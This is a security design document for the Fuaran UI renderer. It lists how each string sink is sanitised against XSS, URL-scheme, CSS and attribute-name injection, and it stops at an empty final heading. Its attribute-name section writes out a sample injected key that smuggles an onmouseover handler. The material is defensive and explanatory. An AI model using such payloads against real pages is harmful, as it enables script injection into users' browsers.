# Fuaran language-tier sanitization contract

This document declares the render-time injection-safety contract for `Fuaran.UI.Renderer`. Every string the renderer pours into a DOM attribute, URL prop, or raw-HTML sink has a declared sanitization posture, documented here so downstream auditors can verify that Fuaran-emitted trees cannot carry an XSS payload through into the host application.

Companion to [`STABILITY.md`](STABILITY.md) — that document declares which surfaces are stable; this one declares which surfaces are safe.

## Scope and threat model

The Fuaran value proposition is that an AI emits the UI. Once a `Node<'Msg>` reaches `Fuaran.UI.Renderer`, AI-emitted text content, AI-emitted markdown, and AI-emitted attribute values must be treated as untrusted input. The renderer is the last line of defence before bytes hit the browser's HTML parser.

Threats in scope:

- **Script injection** via text fields, markdown bodies, or attribute values.
- **Event-handler injection** via `on*=` attributes (`onclick`, `onerror`, …).
- **URL-scheme injection** via `javascript:` / `vbscript:` / unguarded `data:` schemes in `href` / `src` props.
- **Off-origin redirection** via a PROTOCOL-RELATIVE `href` / `src` — a URL with no scheme but a leading pair of slash-ish characters. All four spellings (`//host`, `/\host`, `\\host`, `\/host`) resolve off-origin, because WHATWG URL parsing treats `\` as `/` for a special scheme and reads what follows the pair as an AUTHORITY. On an `href` that is a live off-origin link; on an `Image.src` it is an off-origin request that leaks the Referer. `sanitizeUrl` rejects all four (`//` and `/\` from Phase 298, the backslash-leading pair from Phase 784). A SINGLE leading backslash is NOT in scope: WHATWG reads `\path` as `/path`, an ordinary same-origin path.
- **HTML smuggling** through markdown source containing literal `<script>` / `<iframe>` / `<object>` blocks. Since Phase 292 markdown is rendered by Fuaran's own deterministic GFM renderer (`Markdown.toHtml`), which **escapes raw HTML by construction** (raw HTML is the OUT bucket — see [`docs/MARKDOWN.md`](docs/MARKDOWN.md)); the `sanitizeMarkdownHtml` sweep below is therefore now defence-in-depth over a much smaller surface (it was the primary gate when markdown came from the npm `marked` library, which rendered embedded HTML by default).

Threats out of scope (consumer responsibility):

- **Content Security Policy** — Fuaran's renderer does not set CSP headers; the host application does. It meets two directives halfway. Since Phase 1546 it creates a named Trusted Types policy, so a host sending `require-trusted-types-for 'script'` has a policy to pin; and since Phase 1545 it has a render mode that emits no inline style at all, so a host sending `style-src` with a nonce and no `'unsafe-inline'` has a renderer that can live under it. Sending either header remains the host's act. See "Trusted Types" and "The strict-CSP render mode" below.
- **DOM-clobbering** via author-supplied IDs that match global JavaScript names — author trust boundary.

## Posture per seam

Every place a string makes it to the DOM through `Fuaran.UI.Renderer`:

| Seam | Source of string | Posture | Implementation |
|---|---|---|---|
| `TextSource.Literal` / `Bound` / `I18n` → `prop.text` | AI emission, query resolution, i18n catalog | **Escaped by React** (textContent assignment) | `Render.renderText` |
| `Markdown.toHtml` → `prop.dangerouslySetInnerHTML` | AI-emitted markdown source | **Escaped by construction** (deterministic GFM renderer escapes every text run, escapes raw HTML, routes URLs through `sanitizeUrlOrBlank`) **+ sanitized once, by the producer, on both renderers** as defence-in-depth (strip `<script>`/`<iframe>`/`<object>`/`<embed>`/`<form>`/`<link>`/`<meta>` blocks + `on*=` attributes + `javascript:`/`vbscript:` URLs) | `Renderer.Core` `Markdown.toHtml` → `Sanitize.sanitizeMarkdownHtml` |
| `Theme.toCss` → `prop.dangerouslySetInnerHTML` (via `themeStyleElement`) | Host-supplied `Theme` record, or one decoded by `Theme.fromJson` / projected from a theme manifest | **Per-token floor plus an escape** (Phase 3029). Theme is not part of the §4d JSON contract, but its values are host strings that reach a raw `<style>` sink, so no token is trusted: every value meets `EmissionGrammar.isSafeStylesheetValue`: the one stylesheet-content rule, `isSafeStyleContentValue` (the shared CSS grammar plus a refusal of `<` and `>`, the rule the collected stylesheet below reads too), plus a refusal of `/*`; and a `ColorVar.Hex` must also be a colour (`EmissionGrammar.isColourValue`). A refused token's declaration is omitted, so the variable falls back to the reference stylesheet. The finished sheet then writes any `<` / `>` as a CSS escape. Pinned cross-host by the corpus's `sanitization/` `theme-css` group | `Theme.toCssVariables` / `Theme.toCss`; `themeStyleElement` |
| `ThemeBridge.emitCss` / `tryEmitCss` → a bridge stylesheet the HOST mounts (a `<style>` element or a `.css` file loaded after the reference stylesheet) | A `ThemeManifest` the host supplies — decoded from a DTCG token file or projected from its own stylesheet — and the host's `BridgeOptions.Scope` | **Per-string floor, refusal named in the coverage report** (Phase 3091). The bridge is a stylesheet producer outside the renderer, and it writes three strings it does not own: a token's VALUE (literal mode), a token's NAME (reference mode, inside `var(--…)`) and the SCOPE selector that opens the block. The value and the scope meet the same `EmissionGrammar.isSafeStylesheetValue` the theme stylesheet reads, so a `</style`, a declaration or rule breakout, a CSS escape, `url(` / `expression(` and an unclosed `/*` are all refused; the name must be a custom-property name after normalisation (ASCII letters and digits, `-`, `_`, or a non-ASCII character, and not empty). A refused value or name omits its declaration, so the variable inherits its reference default, and is named in `CoverageReport.Refused` with its host token and reason, never its value. A refused scope (or a blank one) emits nothing: `tryEmitCss` returns `BridgeError.UnsafeScope` and `emitCss` raises `BridgeRefused`. The floor refuses `>`, so a child-combinator scope is refused too. The coverage report renders every host-supplied name and value as an escaped code span, so a `|`, a backtick or a line ending in one cannot break its table or its lines. Safe input emits the bytes it emitted before. One host has this emitter, so the corpus's `theme-css` hostile values are run against it in this repository rather than as a corpus group | `Fuaran.UI.ThemeManifest` `ThemeBridge.tryEmitCss`; `src/Fuaran.UI.ThemeManifest.Tests/ThemeBridgeTests.fs` |
| The **collected stylesheet** → `prop.dangerouslySetInnerHTML` inside one `<style>` element (Phase 1545, strict mode only) | The renderer's own per-node layout declarations — a resolved grid track list, a column count, a gap, a pane weight, a scroll ceiling, a progress width | **Renderer-owned, plus a raw-content floor.** Every value is a renderer-formatted number except the grid track list, which has already passed the §1523 emission grammar at its own site. On top of that, `Csp.isCollectableValue` re-applies `isSafeCssValue` (so a value cannot close its declaration or its rule) **and additionally refuses `<` and `>`**, which the shared grammar does not: those are safe in an attribute (React and the server emitter's `Markup` escape them) and unsafe in raw `<style>` CONTENT, where the HTML parser looks for `</style` before any CSS parser reads the text. That is the Phase 1523 resume-envelope `</script` finding at a new sink. A declaration that fails the floor is dropped and its class registers no rule, so the element keeps a class that styles nothing — which is what a refused value should look like, and the emission site has already marked the refusal in the document | `Renderer.Core` `Csp.isCollectableValue` / `Csp.StyleCollector`; `Renderer.Server` `Render.collectedStyleHtml` |
| Protected email `Link` (`protection: "email"`) → `prop.dangerouslySetInnerHTML` (SSR only) | Resolved link href (post-`sanitizeUrlOrBlank`) + rendered label | **Escaped by construction** — every character of the sanitised `mailto:` href and the label is emitted as a decimal HTML entity (`&#N;`), so no character can open a tag, attribute, or entity of its own; the href has additionally passed `sanitizeUrlOrBlank` before encoding. The CSR arm uses only typed props (no raw HTML) | `Renderer.Server` `Render.fs` `NodeKind.Link` protected arm (Phase 812) |
| `Node.ExtraAttributes` → `prop.custom(k, v)` | Smart-ctor `Node.withExtraAttribute` (prefix-gated) OR `{ node with ExtraAttributes = ... }` (bypass) | **Sanitized at render-time** — data-* / aria-* prefix rule **plus a positive `[A-Za-z0-9-]` character allowlist over the whole key** + value safety check; non-conforming entries dropped, survivors emitted **trimmed**. The server renderer re-checks the key at its emission site (see "Attribute-name injection" below) | `Render.render` → `Sanitize.sanitizeExtraAttributes`; SSR emission site → `Sanitize.isSafeAttributeName` |
| `NodeKind.Drawing` → `DrawingSvg.render` → `prop.dangerouslySetInnerHTML` | AI emission / wire decode (label text, `title`/`desc`, colour + font strings) **and, since Phase 883, the chart lowering's per-mark `DrawStyle.Tip` — built from series-field and category strings taken straight off the data feed, and since Phase 921 the lowering's generated accessible SUMMARY, built from the same strings and carried into the root's `aria-label`** | **Escaped by construction** — the builder emits raw markup, so React's escaping is bypassed on this path and the module XML-escapes every string it writes itself (`& < > " '` → entities), for text content and attribute values alike. Numbers go through `formatNum` (invariant, non-finite → `0`), never string interpolation. There is no attribute-name seam: every attribute name is a renderer-owned literal, and the closed `Shape` DU admits no raw SVG markup, no `d` string and no attribute bag (see `docs/CHARTS-DRAWING-PRIMITIVE-DESIGN.md` §3) | `Renderer.Core` `DrawingSvg.escape`, applied at `emitTip` / the `Label` arm / the root `<title>` + `<desc>` + (Phase 921) the root `aria-label` — the one seam where the escaped string lands in an ATTRIBUTE value rather than element content, which the same escape already covers (`"` and `'` are in its set) / `styleAttrs` |
| `NodeKind.Sparkline` → `Charts.tryLowerSparkline` → `DrawingSvg.render` → `prop.dangerouslySetInnerHTML` (Phase 1098) | AI emission / wire decode — the resolved `float list` and **nothing else** | **No string seam at all.** The sparkline lowering emits one `Polyline` and no text: it writes no `Label`, no `title`/`desc`, no `Tip`, and its only author-derived values are the series NUMBERS, which reach the markup through `formatNum` (invariant; non-finite → `0`), never string interpolation. Its stroke and canvas are renderer-owned literals. So this seam inherits the `Drawing` row's escaping without relying on it — there is no untrusted string on the path. **A lowering that later gained a label or a tip would move to the `Drawing` row's posture and must say so here.** | `Fuaran.UI.Charts.tryLowerSparkline`; `Renderer.Core` `DrawingSvg` |
| `Accessibility.accessibilityAttributes` (via `ElementPlan`) → `prop.custom` | Renderer-controlled keys (`aria-label`, `role`, …); values resolved through `BindingResolver` | **Renderer-controlled keys + React-escaped values** | `Accessibility.accessibilityAttributes` |
| `IconSource s` → `prop.custom("data-icon", s)` | Smart-ctor IconSource | **Escaped by React** (attribute encoder). The icon-contract hook is an EMPTY element — the name rides the `data-icon` attribute only, never text content, and no SVG/glyph path exists in the renderer (a future bundled-glyph path needs its own sanitization arm) | `Render.iconHook` (Tabs / Fact / Metric / Callout / Button) |
| `CellKindErased.Link href` → `prop.href` | AI-emitted grid row + accessor closure | **Sanitized at render-time** — http/https/mailto/tel allowlist; `javascript:`/`vbscript:`/unknown schemes replaced with `about:blank`; relative paths pass through | `Render.renderCell` → `Sanitize.sanitizeUrlOrBlank` |
| `prop.value`, `prop.placeholder` on form inputs | Resolved binding text | **Escaped by React** (attribute encoder) | various `Render.renderForm*` arms |
| `prop.id` (NodeId) | Smart-ctor first positional arg | **Author-trusted** — NodeId is consumer-emitted (in the AI scenario, the AI; in the wire-decode scenario, the JSON decoder); React's attribute encoder applies | `Render.render` |
| `NodeKind.Embed.Src` → `prop.src` on an `<iframe>` (Phase 1111) | AI emission / wire decode | **Sanitized at render-time, through a SEPARATE and STRICTER floor than every other URL slot.** The `embed` egress class admits **`https` and nothing else** — not `http`, and not a schemeless reference either. Both exclusions are deliberate and neither is shared with §19: an embed is fetched and then EXECUTED, so a document delivered over a rewritable channel is an intermediary’s script running in a frame this page created; and a relative reference names a same-origin document, which is precisely the shape where `AllowSameOrigin` together with `AllowScripts` lets the framed document reach its own frame element and remove the `sandbox` attribute. One accepted scheme and no positional test, so this class cannot inherit §19 rule 5’s protocol-relative evasion surface. A refusal **omits the `src` attribute entirely** rather than substituting `about:blank#…`: a frame pointed at a refusal URL renders that page, where a frame with no source is a well-defined empty context that fetches nothing. The destination policy then runs under `EgressClass.Embed`, never `Media` — a composition that declared a CDN for image egress has said nothing about which documents it will run | `Renderer.Core` `Sanitize.sanitizeEmbedSrc` → `Sanitize.sanitizeEmbedSrcForEgress`, at both renderers’ `Embed` arm |
| `NodeKind.Embed.SrcDoc` → `srcdoc` on an `<iframe>` (Phase 3179, D80) | Static inline HTML preview / wire decode | **Hard-sandboxed and scrubbed (`sandbox=""` ALWAYS).** `SrcDoc` is mutually exclusive with `Src`, bounded at decode by `WIRE_FORMAT §21.1` `MaxStringLength` (`1 048 576` code points), refused pre-emit when permissions are requested (`FUARAN201`) or when `<script` blocks / inline `on*=` handlers / tag-interior executable URLs appear (`FUARAN202`), and scrubbed at render via `Sanitize.sanitizeEmbedSrcDoc` (`sanitizeMarkdownHtml` pipeline). All renderers emit `sandbox=""` unconditionally (never `allow-scripts`, never `allow-same-origin`, never `allow="fullscreen"`, never `src`) | `PreEmitValidate` (`FUARAN200`–`FUARAN202`); `Renderer.Core` `Sanitize.sanitizeEmbedSrcDoc` + `ElementPlan.MediaPlan.embed`; TS/Py/Go/Rs renderers |
| `BoxSpec.ThemeScope` → inline `--fuaran-*` custom properties on `Box` (Phase 3179, D80) | Scoped container theme overrides / wire decode | **Closed key grammar + stylesheet-content value grammar at EVERY boundary.** Keys must match `^--fuaran-[a-z0-9-]+$` (`EmissionGrammar.isFuaranCustomPropertyName`) and values must be non-blank and satisfy `EmissionGrammar.isSafeStyleContentValue` (denying `;`, `{`, `}`, `\`, `<`, `>`, `/*`, C0/DEL, unbalanced brackets, and `url(`/`expression(`/`image-set(`/`src(`/`cross-fade(`). Refused at wire decode (`WRONG_TYPE` at `$.kind.themeScope.<key>`), refused pre-emit (`FUARAN203`), and defensively filtered at render (stamping `data-fuaran-css-refused="themeScope"` on unvalidated invalid entries). Emitted only on that `Box`'s container element (and routed through `styleSite` under `CspMode.Strict`), scoping descendants without leaking to ancestors or siblings | `EmissionGrammar.isFuaranCustomPropertyName` / `isSafeThemeScopeValue`; `JsonDecode` across 5 hosts; `PreEmitValidate` (`FUARAN203`); `ElementPlan.LayoutPlan.box` + `Csp.styleSite` |
| The server's export link → `href="data:text/csv;charset=utf-8,…"` + `download` on an `<a>` (Phase 2768) | Resolved grid rows or chart rows (AI emission, query resolution), the node id | **Renderer-minted, never authored; percent-encoded; bounded.** The `data:` refusal every authored URL slot applies does not reach this href because no authored string becomes it: the renderer serialises the rows itself (`GridExport`, RFC 4180 with the formula guard), prepends the fixed `data:text/csv;charset=utf-8,` prefix and percent-encodes the WHOLE file with `Uri.EscapeDataString` (on the TypeScript twin, `encodeURIComponent` plus `!'()*`), so the href carries no `"`, `<`, `>`, `&`, space or newline and cannot leave its attribute or change its scheme. The media type is fixed `text/csv`, which a browser downloads and never renders. `download` is the node id plus `.csv` through the attribute encoder. Above `GridExport.inlineByteLimit` (262,144 UTF-8 bytes of file) no link is written. `RenderPolicy.ReaderExport = Refuse` writes neither the link nor any inline data | `GridExport.inlineHref` / `GridExport.withInlineLink` / `GridExport.withInlineLinks`, `Render.fs` (server) |
| The server's recipe export link → `href="data:application/json;charset=utf-8,…"` + `download` on an `<a>` (Phase 2778, D103) | Canonical `FuaranRecipeV1` JSON (`Recipe.encode`), the node id | **Renderer-minted, never authored; percent-encoded; bounded; disclosure-gated.** Same seam as the CSV export link above: `Recipe.encode` writes canonical CrossHost JSON (`application/json`), `GridExport.recipeDataUrl` prepends `data:application/json;charset=utf-8,` and percent-encodes the entire payload with `Uri.EscapeDataString`, `download` is `<stem>.recipe.json`, and any payload above `GridExport.inlineByteLimit` (262,144 UTF-8 bytes) omits the link. `RenderPolicy.ReaderExport = Refuse` suppresses both the link and inline bytes; `RenderPolicy.RecipeSources` (`SourceDisclosure.ResultOnly` by default) omits raw host-resolved source rows unless the host explicitly permits that source, and D99 withheld-row redaction strips withheld chart values | `Fuaran.UI.Recipe`, `GridExport.recipeInlineHref` / `GridExport.withInlineLinks`, `Render.fs` (server) |
| `NodeKind.Custom` via `IFuaranRuntime.TryRenderCustom` | Host-registered closure | **Host trust boundary** — see below | `Render.renderKind` |

## Trusted Types (Phase 1546)

Trusted Types was listed above as out of scope, a consumer concern. It is a posture now. The rows of
the table above that end in `prop.dangerouslySetInnerHTML` are exactly the inventory a Trusted Types
policy needs, so the client renderer creates one and every raw-HTML sink mints through it. A host
that sends the two directives below has the browser refuse any string reaching those sinks without
passing the renderer's own sanitiser, which turns a declared posture into an enforced one.

```
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types fuaran-renderer
```

| | |
|---|---|
| Policy name | `fuaran-renderer`. A stable public surface: a host writes this exact string into its `trusted-types` directive, so changing it breaks every such host and is a breaking change under [`STABILITY.md`](STABILITY.md). |
| What it wraps | Every raw-HTML DOM sink in the client renderer: the markdown body, the `Drawing` SVG, the `Sparkline` SVG, the chart SVG, the MathML container, the theme `<style>` element, the KaTeX enhancement's own `innerHTML` assignment, and an inline-document `Embed`'s `srcdoc`. React stringifies an attribute value before `setAttribute`, so `srcdoc` is never a React prop: a ref assigns the minted value to the frame's `srcdoc` property, once per document (Phase 3179 follow-up). |
| What `createHTML` does | Applies the floor, `Sanitize.sanitizeMarkdownHtml`, inside the policy (Phase 3034), as the fallback where the API is absent does too, so no value is minted without it. On the renderer's own payloads it changes no byte, because each producer has already made its markup safe, once, on both renderers (Phase 2069): markdown applies `Sanitize.sanitizeMarkdownHtml` inside `Markdown.toHtmlWithEgress`, the SVG, MathML and highlighter builders escape by construction, and `Theme.toCss` and the KaTeX enhancement apply the floor to their own output. |
| What it refuses | Everything but HTML. The policy declares no `createScript` and no `createScriptURL`, so a caller reaching for either through it gets a `TypeError` from the browser. The renderer mints markup and never script. |
| What it does NOT cover | A host-registered custom renderer's output. `NodeKind.Custom` remains the host trust boundary described below, and a registered closure reaching a raw-HTML sink of its own makes its markup safe and mints its own trusted value, through this policy or another: minting vouches for the value and checks nothing. Trusted Types does not move that boundary; it makes the boundaries the renderer already declared enforceable at the browser instead of by review. |
| Server renderer | Not covered, and not applicable. Trusted Types guards DOM sinks; `Fuaran.UI.Renderer.Server` emits an HTML string, so there is no sink to guard. Its seams keep the postures the table above gives them. |

Three properties are worth stating precisely, because each is easy to over-read.

**The sink changes no byte (Phase 2069).** `TrustedTypes.html` used to sweep every payload at the
client's sink, which the server did not do, so any input the sweep changed was a hydration mismatch
and left SSR the less protected tier, and markdown was swept twice per render. The floor now runs in
the producers, which both renderers share, so a browser without the API, a host that sends no
directive, the server renderer and the .NET build all carry the same bytes as a browser that does
enforce. What the missing API costs is the trusted wrapper, which is inert where nothing enforces it.
`Fuaran.UI.Tests/RenderCostTests.fs` and the server's `RendererAgreementTests.fs` pin this over inputs
the sweep would change, and pin the SVG builders' escaping by parsing hostile output back as XML.

**The floor is invariant over the renderer's ordinary payloads, and that is a tested claim.**
`Fuaran.UI.Tests/TrustedTypesTests.fs` pins the invariance against payloads built by the real
emitters, paired with assertions that the sweep still refuses what it always refused. One live
defect was found by that test and fixed in the same change: the sweep matched a dangerous element
name as a bare prefix, so the drawing builder's `<metadata>` provenance element (Phase 643) read as
`<meta>` and lost its opening tag. `Sanitize.sanitizeMarkdownHtml` now requires a tag-name boundary,
which narrows only false positives, because a real element's name has to be delimited for a parser
to read it as that element at all.

**A missing directive entry is reported, not swallowed.** If the host enforces Trusted Types but its
`trusted-types` directive does not name `fuaran-renderer`, the browser refuses to create the policy.
The renderer warns once on the console, naming the policy and the directive, and falls back to the
plain string; the sinks are then refused by the browser, which is the host's own configuration
speaking. Throwing there would break a host that is merely misconfigured, and failing silently would
leave a blank page with no cause.

The seam inventory is enforced rather than remembered: a source-reading test enumerates the raw-HTML
sinks in `src/Fuaran.UI.Renderer/` and fails when one takes a value the policy did not mint. A new
sink is therefore red on the commit that adds it, and the fix is to route it and add its row to the
table above.

## The strict-CSP render mode (Phase 1545)

Inline style is the last directive a Fuaran host cannot close. The renderers set a `style`
attribute for the handful of slots whose value is genuinely continuous, and inject the theme
through an inline `<style>` element, so every deploying host has had to ship
`style-src 'unsafe-inline'`. Under a policy that otherwise forbids everything, inline-style CSS
is the remaining exfiltration channel: an injected style attribute reads the document with
attribute selectors and leaks what it finds through a background URL. A language that owns a URL
floor should not be the reason a host cannot close it.

So a render carries a **posture**, `Csp.CspMode` (in the shared `Fuaran.UI.Renderer.Core` spine):

| | |
|---|---|
| `Permissive` | What every existing entry point builds, and **byte-for-byte the emission the renderers have always produced**. Nothing on this path consults the mode. |
| `Strict of nonce` | Reached BY NAME — `Render.renderWithCsp` / `Render.renderStrict` / `Render.renderWithThemeAndCsp` on the server, `Render.renderWithSourcesAndCsp` on the client. No `style` attribute is emitted anywhere; each continuous value becomes a generated class whose declaration rides one nonce-bearing `<style>` element per render root, and the theme element carries the same nonce. |

The host mints the nonce per response, sends it in its own header —
`Csp.styleSrcDirective` writes the style half, `style-src 'self' 'nonce-…'` and no
`'unsafe-inline'` — and hands the same value to the renderer and to
`DocumentShell.withNonce`, which is what puts it on the shell's scripts too. **Nothing in the
renderer generates a nonce**, for the reason `ScriptRef.Nonce` already gives: a nonce the
document could derive is a nonce an attacker can derive.

### The class name is derived, never allocated

`Csp.generatedClass` hashes the node id, a slot discriminator and the declarations themselves
(`Ids.deterministicCorrelationId`, the FNV-1a already used for correlation ids and already
measured Fable-portable). Two renders of one tree therefore produce identical bytes, which is
what SSR output is held to anyway — cache-stable, and hydration-parity-safe.

The declarations are built by `Csp.Declarations`, **one set of builders both renderers call**.
That sharing is load-bearing rather than tidy: the two tiers legitimately EMIT different bytes
here (the client hands React a camelCase style object where the server writes kebab-case into an
attribute; their progress fills have always formatted the same percentage differently), so the
class cannot be derived from what either tier emits. A tier that built its own pairs would derive
a name the other never generated, and the symptom would be an unstyled element in a hydrated
document — not a failing test. `Fuaran.UI.Tests/StrictCspParityTests.fs` locks which builder each
tier calls at each slot.

### The inventory

Every place either renderer can put CSS into the markup, and what strict mode does with it.
"Token" means the value is drawn from a fixed set and could map to a stylesheet class; "continuous"
means it cannot, and needs a generated declaration.

**`Fuaran.UI.Renderer.Server/Render.fs` — covered by strict mode**

| Site | Declaration | Value | Under `Strict` |
|---|---|---|---|
| `Box` / `Grid` | `grid-template-columns`, `gap` | Continuous — an author track list, or `repeat(N, 1fr)` for an unbounded N; the gap is a pixel count | Generated class, slot `grid` |
| `Box` / `Masonry` | `column-count`, `gap` | Continuous — an unbounded column count and pixel gap | Generated class, slot `masonry` |
| `Box` / `Flex` | `gap` | Continuous — a pixel count | Generated class, slot `flex` |
| `Box` / `ThemeScope` | `--fuaran-*` custom properties | Author-declared per-container token overrides (Phase 3179, D80) | Generated class, slot `theme` |
| `SplitPanel`, left pane | `flex` | Continuous — a float weight | Generated class, slot `split-left` |
| `SplitPanel`, right pane | `flex` | Continuous — `1 - weight` | Generated class, slot `split-right` |
| `ScrollArea` | `max-height`, `max-width` | Continuous — pixel ceilings | Generated class, slot `scroll` |
| `Progress` fill | `width` | Continuous — a resolved percentage | Generated class, slot `progress-fill` |
| `themeStyleElement` | the whole `:root` block | Host-authored `Theme` | The element carries the nonce (`themeStyleElementWithCsp`) |

**`Fuaran.UI.Renderer/Render.fs` — the client twin of all nine, same slots, same derived
classes.** Under `Strict` the client emits the class and no style prop; the declaration is
already in the document the server sent.

**Not covered, and why.** These emit CSS from the CLIENT tier only — markup with no server twin
to hydrate against, so there is no collected stylesheet in the document for a generated class to
name.

| Site | Value | Why it is out |
|---|---|---|
| `Render.fs` — `DataGrid` cell `Progress` fill | Continuous width | The F# server tier renders `DataGrid` as a placeholder and emits no cells at all, so this markup is created after hydration, not adopted from the document |
| `RatingControl.fs` — the per-star `--fuaran-rating-fill` | Continuous fraction | The server's floor for `Rating` is a native radio group — deliberately different markup (`docs/SSR.md`), so again nothing to hydrate onto |
| `AgGridAdapter.fs` (wrapper size, cell progress fill), `AgChartAdapter.fs` (wrapper size) | Token sizes (`100%`, `320px`, `200px`) and one continuous width | These wrap AG Grid / AG Charts, which **write inline styles themselves at runtime** on every element they own. A page that mounts one cannot be served nonce-only whatever this renderer does, so changing three wrapper declarations would buy nothing and would imply a guarantee that is not available |
| `DrawingCanvas.fs` — the canvas a chart with many marks is painted on (Phase 3125) | `width: 100%` and the drawing's own proportion as `aspect-ratio` | Never in a server or string render, which draws the chart's `<svg>`; React and the probe set both through the style object, which `style-src` does not govern |

**Not a style seam at all**, recorded because a reader will ask: `DrawingSvg` emits SVG
**presentation attributes** (`fill=`, `stroke=`, `opacity=`), not a `style` attribute. Those are
markup, not CSS, and no `style-src` directive governs them.

### What the mode claims, and what it does not

- It claims: a document rendered by `Renderer.Server` under `Strict`, and hydrated by
  `Renderer` under `Strict`, contains no `style` attribute and no un-nonced `<style>` element.
  That is asserted in emitted bytes over the style-bearing corpus **and** the wire-format node
  fixtures, with a go-red twin that reintroduces one site —
  `Fuaran.UI.Renderer.Server.Tests/StrictCspTests.fs`.
- It does **not** claim anything about a CLIENT-ONLY strict render. Strict is the hydration
  posture: a nonce has to match the `Content-Security-Policy` header of the response that
  delivered the document, and a render with no such response has nothing to match — a nonce the
  client minted for itself would be exactly the derivable nonce this document refuses to
  generate. A client-only strict render emits the classes and finds no rules behind them.
- It does **not** claim anything about what a HOST puts in `DocumentShell.HtmlAttributes` /
  `BodyAttributes`, or in its own `<head>`. Those bags are host-authored (see the attribute-NAMES
  section below): a host that writes `style` on its own `<body>` has written the CSS it wanted.
- It does **not** narrow the wire. No decoder refuses anything it accepted before; what changed
  is what the renderers emit under a mode nothing reaches by default.

## `Action.Navigate` and the State-key namespace (Phase 782)

The table above covers strings the renderer pours into the **DOM**. Two seams carry a string out of a
decoded tree without touching the DOM at all, and both were unguarded until Phase 782.

**`Action.Navigate` and `popstate` → `IFuaranRuntime.Navigate` / `ClientEffect.Navigate` / `RouteResolver`.**
A route is a URL a host performs, not a URL the renderer emits, so `sanitizeUrlOrBlank` at the `href`/`src`
render sites did not cover it. The shipped `BrowserRuntime` assigns `window.location.hash`, which cannot
execute script — but `IFuaranRuntime.Navigate` is documented as the seam a host wires to its SPA router,
`RouteResolver` selects in-place vs full-reload routes on the server-driven tier, and `location.href` /
`router.push` turn a `javascript:` route into script execution and any absolute URL into an open redirect.
Since Phase 782 (widened to destination egress in Phase 1026 and unified over `popstate` and in-place
routing in Phase 3355) every route path checks the resolved route against `Sanitize.checkDestination`
(`Sanitize.sanitizeUrl` scheme floor plus `EgressClass.Route` destination policy) before any host code or
navigation effect is reached:

- `Render.treeNavigate` / `Render.treeNavigateOutcome` (client renderer) and `Navigation.stepWithRouting`
  (both dispatched `Action.Navigate(_, Self)` and `popstate` history events, through one shared `stepRoute`)
  run `Sanitize.checkDestination` **before** `CanDispatch` and **before** `IFuaranRuntime.Navigate` /
  `RouteResolver`.
- `Driver.interpret` (non-routing and `Blank` effect lowering, after G1 `Validation.validate`) and
  `BoundedActions.runBoundedAction` (which ships in `Fuaran.Program.Bounded` from 0.25.0) run the same
  URL/destination check **before** emitting `ClientEffect.Navigate` or reaching any host code.

A destination refusal performs nothing and emits no effect — `about:blank` would be a navigation the author
did not ask for. On `Navigation.stepWithRouting`, a route that passes the destination check is then put to
`DriverServices.CanDispatch` as `Action.Navigate(TextSource.Literal safeRoute, NavigateTarget.Self)` on
both `popstate` and dispatched `Action.Navigate(_, Self)`; a policy refusal records
`RejectReason.DispatchDenied` (forwarded to `OnReject` by `LiveConnection`) and never calls `RouteResolver`.

The check sits on the **canonical decoded field**. The wire accepts `route` / `href` / `url` / `to`
as spellings of the same thing, so guarding the decoded field covers all four by construction; a
wire-key match would have covered whichever ones someone remembered.

**`Action.SetState` → the State channel.** The State channel is one flat key namespace shared by the
host and every tree it renders, persisting (on the browser path) into one flat `localStorage`
namespace. A decoded tree could therefore address any key the host owned. `StateKeys.HostReservedPrefix`
(`"host."`) splits it: every tree-originated write — `Action.SetState`, a covered control's write-back
default, a `Call … into State` target, a `Switch`'s timed advance and directed steps (`Switch.AutoAdvanceMs`
via `Render.switchAdvanceWriter`, Phase 2702), and the bounded server-driven interpreter — refuses a key under
that prefix (or declared reserved by name via `StateKeyPolicy.declareReserved`, Phase 1550) and records the
refusal. **This is not gate policy**: it holds when `CanDispatch` allows
everything, because which of a host's own key names are sensitive is not something a shipped default
can know.

Stated plainly so it is not over-read: tree writes are **not** re-namespaced into a sandbox. The
declarative write-back loop needs tree writes and tree reads to name the same key, and hosts seed
`BindingSources.State` under those same names. A host slot that matters takes the `host.` prefix; one
that does not is reachable by any tree that renders, exactly as before.

## React's escaping floor

React's `prop.text` (text content), `prop.value`, `prop.placeholder`, and the standard typed attribute setters (`prop.className`, `prop.id`, …) HTML-escape their string arguments before insertion. The Fuaran renderer leans on this floor for the bulk of its text-rendering path. Where the renderer reaches past React's typed surface — `prop.custom`, `prop.href`, `prop.dangerouslySetInnerHTML` — sanitization is the renderer's explicit responsibility, not React's.

**The floor covers attribute VALUES, not attribute NAMES** — see the next section.

## Attribute-name injection (Phase 788)

Every escaping surface in this document escapes attribute *values*. Nothing escapes an attribute *name*: React's attribute encoder escapes the value it is given, and on the server the `Markup` emitter (Phase 2515; `Feliz.ViewEngine` before it, which wrote the same bytes) does the same while writing `" " + name + "=\"" + value + "\""` with the name verbatim.

That asymmetry is not an oversight in either library — **HTML has no escape for an illegal character in an attribute name.** A space inside a name simply starts a *new* attribute and an `=` starts its value, so a key of `data-x=1 onmouseover=alert(document.domain) z` is not a mangled attribute name; it is three attributes, one of them a live event handler. The only sound response is to drop the entry.

So the key gate is a **positive character allowlist** (`[A-Za-z0-9-]`, applied to the whole trimmed key) layered on the `data-` / `aria-` prefix rule and the explicit `on*` / `style` rejects — `Sanitize.isAllowedExtraAttributeKey`. `Sanitize.sanitizeExtraAttributes` emits the **trimmed** key, since the trimmed form is what the gate inspected. The server renderer's emission site re-checks each surviving name with `Sanitize.isSafeAttributeName` as defence in depth, so it does not rest solely on upstream validation remaining correct.

Two scope notes, so the posture is neither overstated nor understated:

- **The reachable path is host-side, not wire-side.** The wire decoder hard-codes `extraAttributes` to `None` (`Fuaran.UI/Generated.fs`, `Ops/JsonDecode.fs`), so a decoded AI emission cannot carry an `ExtraAttributes` entry at all today. The reachable surface is a host or adapter mapping its own untrusted data through `{ node with ExtraAttributes = ... }` — the record-with bypass documented above. If a future phase teaches the decoder to carry `extraAttributes`, this seam becomes wire-reachable with no further change, which is why the gate lives at render time rather than at the decoder.
- **Before Phase 788 the client renderer was saved only by React**, which validates attribute names and refuses to set an invalid one. That is an accidental floor, not a declared posture; the server renderer had no equivalent, and this document previously described the seam as covered by a "key allowlist" when only the prefix was checked.

## Custom-renderer trust boundary

